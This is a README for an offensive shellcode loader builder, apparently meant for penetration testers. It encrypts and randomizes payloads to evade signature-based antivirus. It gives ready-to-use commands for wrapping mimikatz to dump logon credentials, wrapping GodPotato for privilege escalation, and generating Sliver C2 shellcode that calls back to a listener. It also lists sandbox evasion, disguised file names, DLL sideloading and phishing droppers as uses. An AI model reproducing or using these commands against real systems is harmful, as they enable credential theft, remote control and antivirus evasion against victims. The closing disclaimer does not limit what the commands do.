#### AI Disclosure
I made this tool alongside OpenCode. I provided the structure/framework/testing, but OpenCode did most of the coding. 

# Kairos Evader

**Hardened AES-256 encrypted shellcode loader builder for authorized penetration testing.**

Author: **Tyler Ramsbey** - [Kairos Sec](https://kairos-sec.com) - [Hack Smarter](https://hacksmarter.org)

---

## What It Does

Kairos Evader takes raw shellcode (from any C2 framework) or a Windows PE file (EXE, DLL, or .NET assembly) and produces a fully self-contained Windows DLL or EXE with:

- **AES-256-CBC encryption** - payload is encrypted at rest, decrypted only at runtime
- **PE to shellcode conversion** - EXE/DLL/.NET payloads such as GodPotato are converted with [Donut](https://github.com/TheWover/donut), which adds its own compression, random naming, and Chaskey encryption before the AES layer
- **Randomized source code** - every build produces a unique binary with different variable names, function names, and junk code
- **RW → RX memory permissions** - avoids the `PAGE_EXECUTE_READWRITE` behavioral flag
- **Optional sandbox evasion** - configurable sleep delay with timing verification
- **Subsystem-aware EXEs** - console payloads keep a console so their output is visible, GUI payloads and raw shellcode stay silent (override with `--console` / `--gui`)
- **x86 and x64 loaders** - the loader architecture follows the input PE, or set it explicitly with `--donut-arch`

### Limitations

Kairos Evader is designed to bypass signature-based detection (Windows Defender, 
basic AV). It is not designed to bypass enterprise EDR solutions (CrowdStrike, 
SentinelOne, MDE, etc.) that use kernel-level telemetry, userland hooking, and 
behavioral analysis.

Kairos Sec primarily does standard pentesting. Full EDR evasion is not something I do regularly. If you'd like to open a PR to add additional evasion... you should!

## Use Cases

| Format | Use Case |
|--------|----------|
| **DLL** | DLL sideloading / hijacking — place alongside a vulnerable application |
| **EXE** | Droppers, phishing payloads, direct execution |

## Requirements

- **Kali Linux** (or any Linux with the tools below)
- **Python 3.10+**
- **mingw-w64** cross-compiler
- **pycryptodome** Python package
- **Donut** only when converting EXE/DLL payloads (binary in `PATH`, or `pip install donut-shellcode`)

## Installation

```bash
# Clone the repo
git clone https://github.com/tenebrae93/kairos_evader.git
cd kairos_evader

# Install mingw-w64 (if not already installed)
sudo apt install mingw-w64

# Install Python dependencies
pip install -r requirements.txt

# Optional: install Donut for EXE/DLL inputs
pip install donut-shellcode
```

If you prefer the standalone Donut generator, build it and point `--donut` at the binary:

```bash
git clone https://github.com/TheWover/donut.git
cd donut && make
```

## Usage
Generate an EXE
```bash
python3 kairos_evader.py --payload payload.bin --exe updater.exe
```
Generate a DLL
```bash
python3 kairos_evader.py --payload payload.bin --dll comctl32.dll
```
Add sandbox evasion delay
```bash
python3 kairos_evader.py --payload payload.bin --dll comctl32.dll --delay 10
```
Convert an EXE to shellcode and wrap it (Donut runs automatically)
```bash
python3 kairos_evader.py --payload GodPotato.exe --exe SystemPropertiesAdvanced.exe
```
Pass arguments to the converted EXE. Arguments are baked into the Donut
payload at build time — the wrapper does not forward its own command line.
```bash
python3 kairos_evader.py --payload GodPotato.exe --exe svcupdate.exe \
  --donut-args '-p "-cmd \"cmd /c whoami\""'
```
Pass Donut options for .NET assemblies (class, method, runtime)
```bash
python3 kairos_evader.py --payload Helper.dll --exe svcupdate.exe \
  --donut-args '-c Acme.Runtime.Helper -m Run'
```
Keep the console visible (or force a silent GUI build) when wrapping a console EXE
```bash
python3 kairos_evader.py --payload GodPotato.exe --exe svcupdate.exe --console
python3 kairos_evader.py --payload GodPotato.exe --exe svcupdate.exe --gui
```
Full help
```bash
python3 kairos_evader.py -h
```
Diagnose loader issues and keep build artifacts
```bash
python3 kairos_evader.py --payload payload.bin --exe updater.exe --console --debug --keep-temp build_tmp
```
`--debug` builds the loader with checks for BCrypt/VirtualAlloc/VirtualProtect
failures, unhandled-exception reporting, and logging to `%TEMP%\kairos_debug.log`
on the target. GUI builds also show an error dialog for fatal loader errors.
`--keep-temp DIR` retains `loader.c`, `payload.enc`, `payload_raw.bin`, and the
intermediate object file so you can inspect or rebuild manually.

## PE Payloads

When `--payload` is a PE file (EXE, DLL, or .NET assembly), Kairos Evader
converts it with Donut automatically. Both the standalone `donut` binary
(preferred when found on `PATH`, or set with `--donut PATH`) and the
`donut-shellcode` Python module are supported. Kairos supplies the input path
(`-i`) itself; any `-i`/`--input`/`--file` in `--donut-args` is ignored.

### Direct PE conversion

Recent MSVC/UCRT payloads (e.g. mimikatz builds with a `.fptable` section) can
crash in Donut's default in-memory mapping before their entrypoint runs
(Donut issue #173). Pass `--donut-decoy` to enable module overloading:

```bash
python3 kairos_evader.py \
  --payload mimikatz.exe \
  --exe updater.exe \
  --console \
  --donut-decoy \
  --donut-args '-p "\"privilege::debug\" \"sekurlsa::logonpasswords\" \"exit\""'
```

`--donut-decoy` uses `C:\Windows\System32\ieframe.dll` by default; pass
`--donut-decoy PATH` to choose another large system DLL. It works with both
Donut backends (`-j` for the CLI, `decoy=` for the Python module), and an
explicit `-j`/`--decoy` in `--donut-args` takes precedence over the flag. If a
PE has a `.fptable` section and no decoy was supplied, Kairos prints a warning
suggesting `--donut-decoy`.

When passing quoted arguments to `--donut-args`, wrap the whole value in single
quotes and escape inner quotes with `\"` as shown above, or rely on simple
single-word arguments without spaces.

### Prebuilt shellcode from Donut

If you generate shellcode with Donut yourself, embed the decoy there and then
wrap the resulting `.bin`:

```bash
donut -f 1 -a 2 -i mimikatz.exe -o mimikatz.bin \
  -j "C:\Windows\System32\ieframe.dll" \
  -p "\"privilege::debug\" \"sekurlsa::logonpasswords\" \"exit\""

python3 kairos_evader.py --payload mimikatz.bin --exe updater.exe --console
```

Raw shellcode defaults to a GUI (no-console) EXE, so pass `--console` if the
payload prints output or needs a visible console. For 32-bit shellcode, use
`donut -a 1 ...` and add `--donut-arch x86` to Kairos. `--donut-decoy` only
applies to PE inputs and is unnecessary for a prebuilt `.bin` because the decoy
is already embedded in the shellcode.

`--donut-args` accepts the normal Donut switches (`-p/--params`, `-c/--class`,
`-m/--method`, `-r/--runtime`, `-e/--entropy`, `-b/--bypass`, `-z/--compress`,
`-x/--exit`, `-t/--thread`, `-w/--unicode`) and works with both the Donut CLI
and the `donut-shellcode` Python module.

EXE wrappers default to the same subsystem as the input PE: a console payload
such as GodPotato keeps a console so its output and errors are visible, while
GUI payloads and raw shellcode stay silent. Use `--console` or `--gui` to
override.

The loader architecture follows the input PE (32-bit executables get an x86
loader) and can be forced with `--donut-arch x86|x64|both`. A raw shellcode
payload defaults to x64.

## Generating Shellcode 
Kairos Evader is framework-agnostic - it works with any raw shellcode (but has only been tested directly with Sliver and Metasploit). 

When `--payload` points at a PE file (detected by its `MZ`/`PE` header), Kairos Evader runs it through Donut to produce position-independent shellcode before applying the AES-256 layer. Use `--donut` to select a specific generator binary and `--donut-arch` to override the automatically detected architecture.

#### Using Sliver C2
```bash
generate --mtls [LISTENER-IP]:[LISTENER-PORT] --os windows --arch amd64 --format shellcode --save /home/tyler/payload.bin
```

### Disclaimer
This tool is intended for authorized penetration testing and security research only.

Usage of Kairos Evader for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state, and federal laws. The author assumes no liability and is not responsible for any misuse or damage caused by this tool.

Only use this tool in the context of:

- Authorized penetration testing engagements
- Security research in lab environments
- Capture the Flag (CTF) competitions
- Approved red team operations
